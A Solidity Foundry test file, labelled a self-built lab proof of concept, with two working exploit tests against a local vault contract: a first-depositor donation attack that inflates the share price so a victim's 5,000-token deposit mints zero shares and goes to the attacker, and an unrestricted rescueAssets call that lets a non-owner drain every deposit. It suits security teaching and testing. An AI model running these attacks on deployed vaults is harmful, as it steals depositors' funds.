// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {LabToken, LabVault} from "../src/LabVault.sol";

interface Vm {
    function prank(address sender) external;
    function startPrank(address sender) external;
    function stopPrank() external;
}

/// @notice SAMPLE / SELF-BUILT LAB proof of concept. Local Foundry test only.
contract LabVaultTest {
    Vm internal constant vm = Vm(0x7109709ECfa91a80626fF3989D68f67F5b1DD12D);
    address internal constant ATTACKER = address(0xA11CE);
    address internal constant VICTIM = address(0xB0B);

    event Measurement(string label, uint256 value);

    function _assertEq(uint256 actual, uint256 expected, string memory label) internal {
        emit Measurement(label, actual);
        require(actual == expected, label);
    }

    function test_SC01_firstDepositorInflationStealsVictimDeposit() public {
        LabToken token = new LabToken();
        LabVault vault = new LabVault(token);
        token.mint(ATTACKER, 10_000 ether + 1);
        token.mint(VICTIM, 5_000 ether);

        vm.startPrank(ATTACKER);
        token.approve(address(vault), type(uint256).max);
        uint256 attackerShares = vault.deposit(1); // 1 wei -> 1 share
        token.transfer(address(vault), 10_000 ether); // direct donation inflates share price
        vm.stopPrank();

        vm.startPrank(VICTIM);
        token.approve(address(vault), type(uint256).max);
        uint256 victimShares = vault.deposit(5_000 ether);
        vm.stopPrank();

        _assertEq(attackerShares, 1, "attacker shares");
        _assertEq(victimShares, 0, "victim shares for 5000 LAB");
        _assertEq(token.balanceOf(VICTIM), 0, "victim LAB after deposit");
        _assertEq(vault.totalAssets(), 15_000 ether + 1, "vault LAB before redeem");

        vm.prank(ATTACKER);
        uint256 redeemed = vault.redeem(1);
        _assertEq(redeemed, 15_000 ether + 1, "attacker LAB redeemed");
        _assertEq(token.balanceOf(ATTACKER), 15_000 ether + 1, "attacker final LAB");
        _assertEq(redeemed - (10_000 ether + 1), 5_000 ether, "attacker net profit LAB");
    }

    function test_SC02_anyoneCanRescueVaultAssets() public {
        LabToken token = new LabToken();
        LabVault vault = new LabVault(token);
        token.mint(VICTIM, 1_000 ether);

        vm.startPrank(VICTIM);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(1_000 ether);
        vm.stopPrank();

        require(ATTACKER != vault.owner(), "attacker must not be owner");
        vm.prank(ATTACKER);
        vault.rescueAssets(ATTACKER, 1_000 ether);

        _assertEq(token.balanceOf(ATTACKER), 1_000 ether, "attacker LAB after rescue");
        _assertEq(vault.totalAssets(), 0, "vault LAB after rescue");
        _assertEq(vault.sharesOf(VICTIM), 1_000 ether, "victim shares left unbacked");
    }
}
